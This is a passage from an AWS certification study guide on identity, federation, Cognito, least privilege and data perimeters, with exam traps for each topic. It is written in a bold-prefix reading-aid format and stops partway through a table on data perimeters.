# Domain 2: Security, Compliance, and Governance (25%)

> <b>Abo</b>ut 16 <b>o</b>f <b>t</b>he 65 <b>sco</b>red <b>quest</b>ions, <b>ti</b>ed <b>f</b>or <b>t</b>he <b>larg</b>est <b>dom</b>ain.
>
> **How to read this file.** <b>Ea</b>ch <b>top</b>ic <b>cov</b>ers <b>wh</b>at <b>t</b>he <b>thi</b>ng <b>i</b>s <b>i</b>n <b>pla</b>in <b>wor</b>ds, <b>w</b>hy <b>i</b>t <b>exi</b>sts, <b>h</b>ow <b>i</b>t <b>wor</b>ks, <b>h</b>ow <b>t</b>o <b>cho</b>ose <b>betw</b>een <b>opti</b>ons, <b>a</b>nd <b>th</b>en <b>t</b>he **exam trap**. <b>N</b>o <b>oth</b>er <b>cou</b>rse <b>i</b>s <b>assu</b>med. <b>Fin</b>al-<b>we</b>ek <b>revi</b>sion: [06-<b>che</b>at-<b>she</b>et.<b>m</b>d](06-cheat-sheet.md). <b>Abbrevi</b>ations: [00-<b>abbrevi</b>ations-<b>glos</b>sary.<b>m</b>d](00-abbreviations-glossary.md).

## Table of contents

- [IAM <b>founda</b>tions <b>y</b>ou <b>ne</b>ed <b>fir</b>st](#iam-foundations-you-need-first)
- [<b>Ta</b>sk 2.1: <b>Iden</b>tity <b>secu</b>rity](#task-21-identity-security)
- [<b>Ta</b>sk 2.2: <b>Encry</b>ption <b>a</b>nd <b>k</b>ey <b>manag</b>ement](#task-22-encryption-and-key-management)
- [<b>Ta</b>sk 2.3: <b>Mul</b>ti-<b>acco</b>unt <b>gover</b>nance](#task-23-multi-account-governance)
- [<b>Ta</b>sk 2.4: <b>Compl</b>iance <b>requir</b>ements](#task-24-compliance-requirements)
- [<b>Ta</b>sk 2.5: <b>Secu</b>rity <b>a</b>nd <b>respon</b>sible AI <b>cont</b>rols](#task-25-security-and-responsible-ai-controls)
- [<b>Gotc</b>has <b>a</b>nd <b>ex</b>am <b>tra</b>ps](#gotchas-and-exam-traps)
- [<b>Qui</b>ck-<b>rec</b>all <b>summ</b>ary](#quick-recall-summary)

---

## IAM foundations you need first

<b>Nea</b>rly <b>eve</b>ry <b>secu</b>rity <b>ques</b>tion <b>com</b>es <b>do</b>wn <b>t</b>o: *<b>w</b>ho* (<b>princ</b>ipal) <b>c</b>an <b>d</b>o *<b>wh</b>at* (<b>act</b>ion) <b>o</b>n *<b>whi</b>ch <b>reso</b>urce*, *<b>und</b>er <b>whi</b>ch <b>condi</b>tions*. <b>He</b>re's <b>h</b>ow AWS <b>answ</b>ers <b>th</b>at.

**Principals (the "who")**
- **IAM user**: <b>a</b> <b>per</b>son <b>o</b>r <b>a</b>pp <b>wi</b>th **long-term** <b>creden</b>tials (<b>pass</b>word, <b>acc</b>ess <b>ke</b>ys). <b>Avo</b>id <b>th</b>em: <b>lo</b>ng-<b>te</b>rm <b>ke</b>ys <b>le</b>ak.
- **IAM role**: <b>a</b>n <b>iden</b>tity <b>wi</b>th **no permanent credentials**. <b>Some</b>one <b>o</b>r <b>somet</b>hing **assumes** <b>i</b>t <b>a</b>nd <b>rece</b>ives **temporary credentials** (<b>acc</b>ess <b>k</b>ey + <b>sec</b>ret + <b>sess</b>ion <b>tok</b>en, <b>val</b>id 15 <b>minu</b>tes <b>t</b>o 12 <b>hou</b>rs) <b>fr</b>om **STS** (<b>Secu</b>rity <b>Tok</b>en <b>Serv</b>ice). EC2 <b>insta</b>nces, <b>Lam</b>bda <b>funct</b>ions, <b>oth</b>er <b>acco</b>unts <b>a</b>nd <b>feder</b>ated <b>use</b>rs <b>a</b>ll <b>u</b>se <b>rol</b>es. **This is the default answer for access.**
- **Root user**: <b>t</b>he <b>acco</b>unt <b>own</b>er's <b>ema</b>il <b>log</b>in. <b>I</b>t <b>h</b>as <b>unlim</b>ited <b>pow</b>er. <b>Lo</b>ck <b>i</b>t <b>aw</b>ay <b>wi</b>th MFA <b>a</b>nd <b>nev</b>er <b>u</b>se <b>i</b>t <b>d</b>ay <b>t</b>o <b>d</b>ay.

**Policies (the "what")** <b>a</b>re JSON <b>docum</b>ents <b>wi</b>th `Effect` (<b>All</b>ow/<b>De</b>ny), `Action`, `Resource` <b>a</b>nd <b>opti</b>onal `Condition`.

| <b>Pol</b>icy <b>ty</b>pe | <b>Atta</b>ched <b>t</b>o | <b>Wh</b>at <b>i</b>t <b>do</b>es |
|---|---|---|
| **Identity-based policy** | <b>Us</b>er, <b>gro</b>up <b>o</b>r <b>ro</b>le | <b>Wh</b>at <b>th</b>is <b>iden</b>tity <b>m</b>ay <b>d</b>o |
| **Resource-based policy** | <b>A</b> <b>reso</b>urce (S3 <b>buc</b>ket <b>pol</b>icy, KMS <b>k</b>ey <b>pol</b>icy, SQS <b>que</b>ue <b>pol</b>icy, <b>ro</b>le **trust policy**) | <b>W</b>ho <b>m</b>ay <b>acc</b>ess <b>th</b>is <b>reso</b>urce, **including principals in other accounts** |
| **Permissions boundary** | <b>Us</b>er <b>o</b>r <b>ro</b>le | <b>T</b>he **maximum** <b>th</b>at <b>iden</b>tity <b>poli</b>cies <b>c</b>an <b>gra</b>nt (<b>a</b> <b>ceil</b>ing) |
| **Session policy** | <b>Pas</b>sed <b>wh</b>en <b>assu</b>ming <b>a</b> <b>ro</b>le | <b>Furt</b>her <b>lim</b>its <b>th</b>at <b>o</b>ne <b>sess</b>ion |
| **SCP** (<b>Serv</b>ice <b>Cont</b>rol <b>Pol</b>icy) | AWS <b>Organiz</b>ations <b>acco</b>unt <b>o</b>r OU | <b>Ceil</b>ing <b>o</b>n <b>wh</b>at **principals in those accounts** <b>c</b>an <b>d</b>o |
| **RCP** (<b>Reso</b>urce <b>Cont</b>rol <b>Pol</b>icy) | AWS <b>Organiz</b>ations <b>acco</b>unt <b>o</b>r OU | <b>Ceil</b>ing <b>o</b>n <b>wh</b>at <b>c</b>an <b>b</b>e <b>do</b>ne **to resources in those accounts** |

**How AWS evaluates a request** (<b>memo</b>rize <b>th</b>is):
1. <b>A</b>n **explicit Deny** <b>anyw</b>here <b>wi</b>ns. <b>Alw</b>ays.
2. <b>Other</b>wise, <b>eve</b>ry <b>appli</b>cable **ceiling** (SCP, RCP, <b>permis</b>sions <b>boun</b>dary, <b>sess</b>ion <b>pol</b>icy) <b>mu</b>st <b>all</b>ow <b>i</b>t.
3. <b>A</b>nd <b>somet</b>hing <b>mu</b>st **grant** <b>i</b>t (<b>a</b>n <b>iden</b>tity <b>pol</b>icy <b>o</b>r <b>a</b> <b>reso</b>urce <b>pol</b>icy).
4. <b>I</b>f <b>noth</b>ing <b>all</b>ows <b>i</b>t, <b>t</b>he <b>res</b>ult <b>i</b>s <b>t</b>he **implicit deny** (<b>t</b>he <b>defa</b>ult).

<b>Ceil</b>ings <b>nev</b>er *<b>gra</b>nt* <b>anyt</b>hing. <b>A</b>n SCP <b>th</b>at "<b>all</b>ows S3" <b>giv</b>es <b>nob</b>ody S3 <b>acc</b>ess. <b>I</b>t <b>on</b>ly <b>sto</b>ps <b>any</b>one <b>i</b>n <b>th</b>at <b>acco</b>unt <b>fr</b>om <b>gett</b>ing *<b>mo</b>re* <b>th</b>an <b>th</b>at.

**Cross-account access** <b>wor</b>ks <b>i</b>n <b>t</b>wo <b>wa</b>ys:
- **Assume a role** <b>i</b>n <b>t</b>he <b>oth</b>er <b>acco</b>unt: <b>t</b>he <b>ro</b>le's **trust policy** <b>nam</b>es <b>w</b>ho <b>m</b>ay <b>ass</b>ume <b>i</b>t, <b>a</b>nd <b>t</b>he <b>ro</b>le's <b>permi</b>ssion <b>pol</b>icy <b>sa</b>ys <b>wh</b>at <b>th</b>ey <b>c</b>an <b>d</b>o. <b>T</b>he <b>cal</b>ler <b>al</b>so <b>nee</b>ds `sts:AssumeRole` <b>permi</b>ssion <b>i</b>n <b>the</b>ir <b>o</b>wn <b>acco</b>unt.
- **Resource policy** <b>th</b>at <b>dire</b>ctly <b>all</b>ows <b>t</b>he <b>oth</b>er <b>acco</b>unt's <b>princ</b>ipal (S3 <b>buc</b>ket <b>pol</b>icy, KMS <b>k</b>ey <b>pol</b>icy, <b>a</b>nd <b>s</b>o <b>o</b>n). <b>T</b>he <b>cal</b>ler <b>kee</b>ps <b>the</b>ir <b>o</b>wn <b>iden</b>tity.

**Conditions** <b>ma</b>ke <b>poli</b>cies <b>prec</b>ise. <b>Y</b>ou'll <b>s</b>ee <b>the</b>se <b>ke</b>ys <b>const</b>antly:
- `aws:PrincipalOrgID`: <b>t</b>he <b>cal</b>ler <b>belo</b>ngs <b>t</b>o <b>m</b>y AWS <b>Organi</b>zation.
- `aws:ResourceOrgID`: <b>t</b>he <b>reso</b>urce <b>belo</b>ngs <b>t</b>o <b>m</b>y <b>Organi</b>zation.
- `aws:SourceVpce` / `aws:SourceVpc` / `aws:SourceIp`: <b>t</b>he <b>requ</b>est <b>ca</b>me <b>thro</b>ugh <b>th</b>is VPC <b>endp</b>oint, VPC <b>o</b>r IP <b>ran</b>ge.
- `aws:RequestedRegion`: <b>whi</b>ch <b>Reg</b>ion <b>t</b>he API <b>ca</b>ll <b>targ</b>ets.
- `aws:PrincipalTag/…`, `aws:ResourceTag/…`: <b>ta</b>gs <b>o</b>n <b>t</b>he <b>cal</b>ler <b>o</b>r <b>t</b>he <b>reso</b>urce (<b>t</b>he <b>bas</b>is <b>o</b>f ABAC).
- `aws:MultiFactorAuthPresent`, `aws:SecureTransport` (<b>t</b>he <b>requ</b>est <b>us</b>ed TLS).

---

## Task 2.1: Identity security

### Workforce single sign-on and federation (skill 2.1.1) `[also: SCS]`

**The problem.** <b>A</b> <b>comp</b>any <b>h</b>as 2,000 <b>emplo</b>yees <b>a</b>nd 200 AWS <b>acco</b>unts. <b>Crea</b>ting IAM <b>use</b>rs <b>i</b>n <b>ea</b>ch <b>acco</b>unt <b>i</b>s <b>unmana</b>geable: <b>wh</b>en <b>some</b>one <b>lea</b>ves, <b>y</b>ou'd <b>ha</b>ve <b>t</b>o <b>fi</b>nd <b>a</b>nd <b>del</b>ete <b>th</b>em <b>every</b>where. <b>Emplo</b>yees <b>alre</b>ady <b>ha</b>ve <b>a</b> <b>corpo</b>rate <b>log</b>in (<b>Ok</b>ta, <b>Micro</b>soft <b>Ent</b>ra ID, <b>Goo</b>gle). **Federation** <b>mea</b>ns AWS <b>tru</b>sts <b>th</b>at <b>corpo</b>rate <b>log</b>in (<b>t</b>he **IdP**, <b>iden</b>tity <b>prov</b>ider) <b>inst</b>ead <b>o</b>f <b>keep</b>ing <b>i</b>ts <b>o</b>wn <b>use</b>rs.

**Protocols**
- **SAML 2.0**: <b>t</b>he IdP <b>sig</b>ns <b>a</b>n XML "<b>asser</b>tion" <b>say</b>ing <b>w</b>ho <b>t</b>he <b>us</b>er <b>i</b>s <b>a</b>nd <b>whi</b>ch <b>gro</b>ups <b>th</b>ey're <b>i</b>n. <b>Us</b>ed <b>f</b>or <b>workf</b>orce SSO.
- **OIDC** (OpenID <b>Conn</b>ect): <b>a</b> <b>mod</b>ern JSON/JWT-<b>bas</b>ed <b>equiv</b>alent <b>bui</b>lt <b>o</b>n OAuth 2.0. <b>Us</b>ed <b>b</b>y <b>w</b>eb <b>ap</b>ps, <b>mob</b>ile <b>ap</b>ps <b>a</b>nd CI/CD <b>syst</b>ems.
- **SCIM** (<b>Sys</b>tem <b>f</b>or <b>Cro</b>ss-<b>dom</b>ain <b>Iden</b>tity <b>Manag</b>ement): **automatically creates, updates and removes users and groups** <b>i</b>n AWS <b>wh</b>en HR <b>chan</b>ges <b>th</b>em <b>i</b>n <b>t</b>he IdP. <b>With</b>out SCIM, <b>us</b>er <b>lis</b>ts <b>dri</b>ft <b>o</b>ut <b>o</b>f <b>da</b>te.

**AWS IAM Identity Center (successor to AWS SSO)** <b>i</b>s <b>t</b>he <b>recomm</b>ended <b>workf</b>orce <b>solu</b>tion:
1. <b>Conn</b>ect <b>a</b>n <b>iden</b>tity <b>sou</b>rce: <b>a</b>n **external IdP via SAML 2.0, plus SCIM** <b>f</b>or <b>autom</b>atic <b>provis</b>ioning, <b>o</b>r **Active Directory** (AWS <b>Mana</b>ged <b>Micro</b>soft AD, <b>o</b>r AD <b>Conne</b>ctor <b>t</b>o <b>o</b>n-<b>pr</b>em AD), <b>o</b>r <b>Iden</b>tity <b>Cen</b>ter's <b>o</b>wn <b>direc</b>tory.
2. <b>Cre</b>ate **permission sets**, <b>reus</b>able <b>bund</b>les <b>o</b>f <b>poli</b>cies ("ReadOnly", "DBA", "<b>Adm</b>in").
3. **Assign** <b>gro</b>ups + <b>permi</b>ssion <b>se</b>ts <b>t</b>o <b>acco</b>unts ("<b>gro</b>up `DataTeam` <b>ge</b>ts `DBA` <b>i</b>n <b>t</b>he 12 <b>da</b>ta <b>acco</b>unts"). <b>Iden</b>tity <b>Cen</b>ter <b>crea</b>tes <b>matc</b>hing IAM <b>rol</b>es <b>i</b>n <b>ea</b>ch <b>acco</b>unt <b>automat</b>ically.
4. <b>Use</b>rs <b>si</b>gn <b>in</b>to <b>o</b>ne **AWS access portal** <b>a</b>nd <b>pi</b>ck <b>a</b>n <b>acco</b>unt <b>a</b>nd <b>ro</b>le. <b>T</b>he CLI <b>wor</b>ks <b>thro</b>ugh `aws sso login`.

<b>Ext</b>ras: MFA, **ABAC attributes** <b>pas</b>sed <b>fr</b>om <b>t</b>he IdP (<b>depar</b>tment, <b>co</b>st <b>cen</b>ter) <b>a</b>nd <b>usa</b>ble <b>i</b>n <b>poli</b>cies, **trusted identity propagation** (<b>t</b>he <b>us</b>er's <b>iden</b>tity <b>flo</b>ws <b>in</b>to <b>analy</b>tics <b>serv</b>ices <b>su</b>ch <b>a</b>s <b>Reds</b>hift, QuickSight <b>a</b>nd <b>La</b>ke <b>Forma</b>tion, <b>s</b>o <b>da</b>ta <b>acc</b>ess <b>i</b>s <b>p</b>er <b>us</b>er), <b>a</b>nd **delegated administration** (<b>r</b>un <b>Iden</b>tity <b>Cen</b>ter <b>fr</b>om <b>a</b> <b>mem</b>ber <b>acco</b>unt <b>inst</b>ead <b>o</b>f <b>t</b>he <b>manag</b>ement <b>acco</b>unt).

<b>Oth</b>er <b>feder</b>ation <b>opti</b>ons:
- **Direct IAM federation**: <b>a</b> SAML <b>o</b>r OIDC <b>iden</b>tity <b>prov</b>ider <b>confi</b>gured <b>i</b>n <b>a</b> <b>sin</b>gle <b>acco</b>unt. <b>On</b>ly <b>f</b>or <b>spec</b>ial <b>cas</b>es.
- **OIDC for CI/CD**: GitHub <b>Acti</b>ons, GitLab <b>a</b>nd <b>oth</b>ers <b>g</b>et **short-lived role credentials with no stored access keys**. <b>T</b>he <b>ro</b>le's <b>tru</b>st <b>pol</b>icy <b>che</b>cks <b>t</b>he <b>tok</b>en's `sub` <b>cla</b>im (<b>f</b>or <b>exam</b>ple <b>on</b>ly `repo:myorg/myrepo:ref:refs/heads/main`), <b>s</b>o <b>oth</b>er <b>reposi</b>tories <b>c</b>an't <b>u</b>se <b>i</b>t.
- **Cognito** <b>i</b>s <b>f</b>or <b>yo</b>ur **customers**, <b>n</b>ot <b>emplo</b>yees (<b>ne</b>xt <b>ski</b>ll).

**Exam traps**
- "<b>Sin</b>gle <b>si</b>gn-<b>o</b>n <b>t</b>o 200 <b>acco</b>unts <b>usi</b>ng <b>Ent</b>ra ID <b>gro</b>ups, <b>wi</b>th <b>autom</b>atic <b>us</b>er <b>lifec</b>ycle" → **Identity Center + SAML + SCIM**.
- "CI <b>pipe</b>line <b>mu</b>st <b>dep</b>loy <b>t</b>o AWS <b>with</b>out <b>lo</b>ng-<b>te</b>rm <b>acc</b>ess <b>ke</b>ys" → **OIDC identity provider + role with a `sub` condition**.

### Application authentication and authorization (skill 2.1.2) `[also: DVA]`

**Authentication (authN)** = <b>prov</b>ing <b>w</b>ho <b>y</b>ou <b>a</b>re. **Authorization (authZ)** = <b>deci</b>ding <b>wh</b>at <b>y</b>ou <b>m</b>ay <b>d</b>o.

**Amazon Cognito user pools: a user directory for your app's customers.**
- <b>Si</b>gn-<b>u</b>p, <b>si</b>gn-<b>i</b>n, <b>pass</b>word <b>poli</b>cies, MFA, <b>ema</b>il/<b>pho</b>ne <b>verifi</b>cation, <b>a</b>nd **social and enterprise login** (<b>Goo</b>gle, <b>App</b>le, SAML, OIDC).
- <b>Aft</b>er <b>log</b>in, <b>Cogn</b>ito <b>iss</b>ues **JWTs**: <b>a</b>n **ID token** (<b>w</b>ho <b>t</b>he <b>us</b>er <b>i</b>s), <b>a</b>n **access token** (<b>wh</b>at <b>t</b>he <b>us</b>er <b>m</b>ay <b>ca</b>ll, <b>a</b>s *<b>sco</b>pes*) <b>a</b>nd <b>a</b> **refresh token** (<b>t</b>o <b>g</b>et <b>n</b>ew <b>tok</b>ens <b>lat</b>er).
- **OAuth 2.0 flows**:
  - **Authorization code + PKCE** (<b>Pro</b>of <b>K</b>ey <b>f</b>or <b>Co</b>de <b>Exch</b>ange): <b>f</b>or <b>w</b>eb <b>a</b>nd <b>mob</b>ile <b>ap</b>ps <b>wi</b>th <b>a</b> <b>us</b>er <b>pres</b>ent. PKCE <b>sto</b>ps <b>interc</b>epted <b>cod</b>es <b>fr</b>om <b>bei</b>ng <b>reu</b>sed.
  - **Client credentials**: **machine-to-machine**, <b>n</b>o <b>us</b>er. <b>A</b> <b>back</b>end <b>serv</b>ice <b>authent</b>icates <b>wi</b>th <b>i</b>ts <b>cli</b>ent ID <b>a</b>nd <b>sec</b>ret <b>a</b>nd <b>rece</b>ives <b>a</b> <b>tok</b>en <b>wi</b>th **custom scopes** <b>defi</b>ned <b>o</b>n <b>a</b> **resource server** (<b>f</b>or <b>exam</b>ple `orders/read`).
- **Lambda triggers** <b>custo</b>mize <b>ste</b>ps (<b>p</b>re <b>si</b>gn-<b>u</b>p <b>che</b>cks, **pre-token generation** <b>t</b>o <b>a</b>dd <b>cla</b>ims <b>su</b>ch <b>a</b>s `tenant_id`). **Threat protection** <b>dete</b>cts <b>compro</b>mised <b>creden</b>tials <b>a</b>nd <b>ris</b>ky <b>si</b>gn-<b>i</b>ns.

**Cognito identity pools: swap a login token for temporary AWS credentials.**
<b>Wh</b>en <b>t</b>he <b>a</b>pp (<b>mob</b>ile, <b>f</b>or <b>exam</b>ple) <b>mu</b>st <b>ca</b>ll AWS <b>dire</b>ctly (<b>upl</b>oad <b>t</b>o S3), <b>a</b>n <b>iden</b>tity <b>po</b>ol <b>excha</b>nges <b>t</b>he <b>us</b>er's <b>tok</b>en (<b>fr</b>om <b>a</b> <b>us</b>er <b>po</b>ol, <b>Goo</b>gle, SAML…) <b>f</b>or **temporary IAM role credentials**. <b>Ro</b>le <b>mapp</b>ing <b>choo</b>ses <b>t</b>he <b>ro</b>le <b>b</b>y <b>us</b>er <b>attri</b>butes, <b>a</b>nd **principal tags** <b>fr</b>om <b>tok</b>en <b>cla</b>ims <b>ena</b>ble ABAC (<b>ea</b>ch <b>us</b>er <b>on</b>ly <b>reac</b>hes <b>the</b>ir <b>o</b>wn S3 <b>pre</b>fix).

**Where the token gets checked**
- **API Gateway authorizers**: <b>a</b> <b>Cogn</b>ito <b>autho</b>rizer (REST), <b>a</b> JWT <b>autho</b>rizer (HTTP API), <b>a</b> **Lambda authorizer** (<b>yo</b>ur <b>o</b>wn <b>log</b>ic, <b>a</b>ny <b>tok</b>en <b>ty</b>pe), <b>o</b>r IAM (SigV4-<b>sig</b>ned <b>requ</b>ests).
- **ALB authentication**: <b>t</b>he ALB <b>its</b>elf <b>lo</b>gs <b>use</b>rs <b>i</b>n <b>thro</b>ugh OIDC <b>o</b>r <b>Cogn</b>ito <b>bef</b>ore <b>traf</b>fic <b>reac</b>hes <b>t</b>he <b>a</b>pp.

**Amazon Verified Permissions: fine-grained authorization inside the app.**
<b>Inst</b>ead <b>o</b>f <b>ha</b>rd-<b>cod</b>ing "<b>mana</b>gers <b>c</b>an <b>appr</b>ove <b>expe</b>nses <b>und</b>er $5,000 <b>i</b>n <b>the</b>ir <b>depar</b>tment" <b>i</b>n <b>co</b>de, <b>y</b>ou <b>wri</b>te <b>poli</b>cies <b>i</b>n **Cedar** (<b>a</b> <b>pol</b>icy <b>lang</b>uage) <b>a</b>nd <b>t</b>he <b>a</b>pp <b>as</b>ks <b>Veri</b>fied <b>Permis</b>sions "<b>m</b>ay <b>us</b>er <b>X</b> <b>d</b>o <b>act</b>ion <b>Y</b> <b>o</b>n <b>reso</b>urce <b>Z</b>?". <b>Poli</b>cies <b>a</b>re <b>cent</b>ral, <b>audit</b>able <b>a</b>nd <b>test</b>able.

**EKS Pod Identity: AWS permissions for Kubernetes pods.**
<b>Ea</b>ch <b>p</b>od <b>sho</b>uld <b>ha</b>ve <b>i</b>ts <b>o</b>wn <b>lea</b>st-<b>privi</b>lege IAM <b>ro</b>le, <b>n</b>ot <b>t</b>he <b>no</b>de's <b>ro</b>le (<b>whi</b>ch <b>wou</b>ld <b>gi</b>ve <b>eve</b>ry <b>p</b>od <b>o</b>n <b>th</b>at <b>no</b>de <b>t</b>he <b>sa</b>me <b>permis</b>sions). <b>Wi</b>th <b>P</b>od <b>Iden</b>tity <b>y</b>ou <b>cre</b>ate <b>a</b>n **association** (<b>clus</b>ter + <b>names</b>pace + <b>serv</b>ice <b>acco</b>unt → IAM <b>ro</b>le). <b>T</b>he **Pod Identity Agent** <b>o</b>n <b>ea</b>ch <b>no</b>de <b>han</b>ds <b>t</b>he <b>p</b>od <b>tempo</b>rary <b>creden</b>tials. <b>I</b>t's <b>simp</b>ler <b>th</b>an <b>t</b>he <b>old</b>er **IRSA** (<b>n</b>o OIDC <b>prov</b>ider <b>p</b>er <b>clus</b>ter, <b>a</b>nd <b>rol</b>es <b>a</b>re <b>reus</b>able <b>acr</b>oss <b>clus</b>ters), <b>a</b>nd <b>ad</b>ds **session tags** (<b>clus</b>ter, <b>names</b>pace) <b>f</b>or ABAC. <b>Prefe</b>rred <b>f</b>or <b>n</b>ew <b>clus</b>ters.

**Exam traps**
- "<b>Serv</b>ice-<b>t</b>o-<b>serv</b>ice API <b>cal</b>ls <b>autho</b>rized <b>b</b>y OAuth <b>sco</b>pes" → **Cognito client credentials + resource server custom scopes**.
- "<b>Mob</b>ile <b>use</b>rs <b>upl</b>oad <b>dire</b>ctly <b>t</b>o <b>the</b>ir <b>o</b>wn S3 <b>fol</b>der" → **Cognito identity pool + ABAC on the S3 prefix**.
- "<b>Po</b>ds <b>ne</b>ed <b>lea</b>st-<b>privi</b>lege AWS <b>acc</b>ess" → **EKS Pod Identity**.
- "<b>Comp</b>lex <b>busi</b>ness <b>permi</b>ssion <b>rul</b>es <b>mana</b>ged <b>outs</b>ide <b>co</b>de" → **Verified Permissions (Cedar)**.

### Least privilege, cross-account access and temporary credentials (skill 2.1.3) `[also: SCS]`

**Least privilege** <b>mea</b>ns <b>gran</b>ting <b>on</b>ly <b>t</b>he <b>permis</b>sions <b>nee</b>ded, <b>a</b>nd <b>noth</b>ing <b>mo</b>re. <b>Too</b>ls <b>f</b>or <b>gett</b>ing <b>the</b>re:

- **Roles + STS everywhere**: <b>tempo</b>rary <b>creden</b>tials <b>exp</b>ire, <b>s</b>o <b>a</b> <b>le</b>ak <b>i</b>s <b>ti</b>me-<b>limi</b>ted. <b>Ke</b>ep <b>sess</b>ion <b>durat</b>ions <b>sho</b>rt <b>a</b>nd <b>requ</b>ire MFA <b>f</b>or <b>sensi</b>tive <b>rol</b>es (`aws:MultiFactorAuthPresent`).
- **Cross-account roles**: <b>t</b>he <b>tru</b>st <b>pol</b>icy <b>nam</b>es <b>t</b>he <b>trus</b>ted <b>acco</b>unt. <b>T</b>o <b>tru</b>st "<b>a</b>ny <b>acco</b>unt <b>i</b>n <b>o</b>ur <b>o</b>rg" <b>u</b>se `aws:PrincipalOrgID`.
- **External ID** (<b>t</b>he *<b>conf</b>used <b>dep</b>uty* <b>prob</b>lem): <b>a</b> <b>ven</b>dor (<b>s</b>ay <b>a</b> <b>monit</b>oring SaaS) <b>assu</b>mes <b>rol</b>es <b>i</b>n <b>ma</b>ny <b>custo</b>mers' <b>acco</b>unts. <b>With</b>out <b>a</b> <b>che</b>ck, <b>anot</b>her <b>cust</b>omer <b>o</b>f <b>t</b>he <b>ven</b>dor <b>cou</b>ld <b>tri</b>ck <b>t</b>he <b>ven</b>dor <b>in</b>to <b>usi</b>ng *<b>yo</b>ur* <b>ro</b>le ARN. <b>F</b>ix: <b>yo</b>ur <b>ro</b>le's <b>tru</b>st <b>pol</b>icy <b>requ</b>ires <b>a</b>n **`sts:ExternalId`** <b>val</b>ue <b>uni</b>que <b>t</b>o <b>y</b>ou, <b>whi</b>ch <b>t</b>he <b>ven</b>dor <b>sen</b>ds <b>wh</b>en <b>assu</b>ming <b>t</b>he <b>ro</b>le.
- **Resource-based policies**: <b>dir</b>ect <b>cro</b>ss-<b>acco</b>unt <b>acc</b>ess <b>with</b>out <b>ro</b>le <b>switc</b>hing (S3, KMS, SQS, SNS, <b>Lam</b>bda, <b>Secr</b>ets <b>Mana</b>ger).
- **Permissions boundaries**: <b>l</b>et <b>devel</b>opers **create their own IAM roles** <b>with</b>out <b>escal</b>ating <b>privi</b>lege. <b>T</b>he <b>ru</b>le: "<b>y</b>ou <b>m</b>ay <b>cre</b>ate <b>rol</b>es <b>on</b>ly <b>i</b>f <b>y</b>ou <b>att</b>ach <b>boun</b>dary <b>X</b>", <b>a</b>nd <b>boun</b>dary <b>X</b> <b>ca</b>ps <b>tho</b>se <b>rol</b>es, <b>s</b>o <b>th</b>ey <b>c</b>an <b>nev</b>er <b>exc</b>eed <b>i</b>t.
- **Session policies**: <b>pas</b>sed <b>wi</b>th `AssumeRole` <b>t</b>o <b>nar</b>row <b>o</b>ne <b>sess</b>ion <b>furt</b>her. <b>Th</b>is <b>i</b>s <b>t</b>he <b>bas</b>is <b>o</b>f <b>t</b>he **token vending machine** <b>f</b>or SaaS: <b>a</b> <b>back</b>end <b>assu</b>mes <b>a</b> <b>bro</b>ad <b>ro</b>le <b>b</b>ut <b>pas</b>ses <b>a</b> <b>sess</b>ion <b>pol</b>icy (<b>o</b>r <b>sess</b>ion <b>ta</b>gs) <b>limi</b>ting <b>t</b>he <b>sess</b>ion <b>t</b>o <b>o</b>ne <b>ten</b>ant's <b>da</b>ta.
- **ABAC**: <b>wri</b>te <b>o</b>ne <b>pol</b>icy <b>usi</b>ng <b>ta</b>gs (`aws:PrincipalTag/project` <b>mu</b>st <b>equ</b>al `aws:ResourceTag/project`) <b>inst</b>ead <b>o</b>f <b>hund</b>reds <b>o</b>f <b>p</b>er-<b>reso</b>urce <b>poli</b>cies. <b>N</b>ew <b>proj</b>ects <b>ne</b>ed <b>on</b>ly <b>ta</b>gs, <b>n</b>ot <b>n</b>ew <b>poli</b>cies.
- **IAM Access Analyzer**: **generates policies** <b>fr</b>om <b>act</b>ual CloudTrail <b>acti</b>vity (<b>sta</b>rt <b>bro</b>ad, <b>th</b>en <b>tigh</b>ten <b>t</b>o <b>wh</b>at <b>w</b>as <b>rea</b>lly <b>us</b>ed) <b>a</b>nd <b>repo</b>rts **unused access** (<b>rol</b>es, <b>ke</b>ys <b>a</b>nd <b>permis</b>sions <b>n</b>ot <b>us</b>ed <b>f</b>or <b>N</b> <b>da</b>ys).

**Exam traps**
- "SaaS <b>back</b>end <b>giv</b>es <b>ea</b>ch <b>ten</b>ant <b>sco</b>ped <b>tempo</b>rary <b>acc</b>ess <b>t</b>o <b>i</b>ts <b>o</b>wn S3 <b>pre</b>fix" → **token vending machine: AssumeRole + session policy / session tags**.
- "<b>A</b> <b>thi</b>rd-<b>par</b>ty <b>ven</b>dor <b>nee</b>ds <b>acc</b>ess <b>t</b>o <b>o</b>ur <b>acco</b>unt <b>secu</b>rely" → **cross-account role with an external ID**.
- "<b>Devel</b>opers <b>mu</b>st <b>cre</b>ate <b>rol</b>es <b>f</b>or <b>the</b>ir <b>Lamb</b>das <b>with</b>out <b>bei</b>ng <b>ab</b>le <b>t</b>o <b>esca</b>late <b>privi</b>leges" → **permissions boundary**.

### Data perimeters and external access validation (skill 2.1.4) `[also: SCS]`

**What a data perimeter is.** <b>A</b> <b>s</b>et <b>o</b>f <b>preve</b>ntive <b>guard</b>rails <b>th</b>at <b>ens</b>ure **only trusted identities** <b>acc</b>ess **trusted resources** <b>fr</b>om **expected networks**. <b>Ev</b>en <b>i</b>f <b>some</b>one <b>ste</b>als <b>val</b>id <b>creden</b>tials, <b>o</b>r <b>a</b> <b>devel</b>oper <b>misconf</b>igures <b>a</b> <b>buc</b>ket <b>pol</b>icy, <b>da</b>ta <b>c</b>an't <b>lea</b>ve <b>o</b>r <b>b</b>e <b>reac</b>hed <b>fr</b>om <b>outs</b>ide.

<b>The</b>re <b>a</b>re <b>thr</b>ee <b>perim</b>eters, <b>ea</b>ch <b>answe</b>ring <b>a</b> <b>diffe</b>rent "<b>wh</b>at <b>i</b>f":

| <b>Perim</b>eter | <b>Ques</b>tion | <b>Cont</b>rol | <b>K</b>ey <b>condi</b>tion |
|---|---|---|---|
| **Identity** | <b>C</b>an <b>some</b>one *<b>outs</b>ide* <b>m</b>y <b>o</b>rg <b>acc</b>ess *<b>m</b>y* <b>resou</b>rces? | **RCPs** (<b>o</b>rg-<b>wi</b>de, <b>o</b>n <b>resou</b>rces) <b>a</b>nd <b>reso</b>urce <b>poli</b>cies | <b>De</b>ny <b>unl</b>ess `aws:PrincipalOrgID` = <b>m</b>y <b>o</b>rg, <b>exc</b>ept AWS <b>serv</b>ices <b>act</b>ing <b>f</b>or <b>y</b>ou (`aws:PrincipalIsAWSService`) |
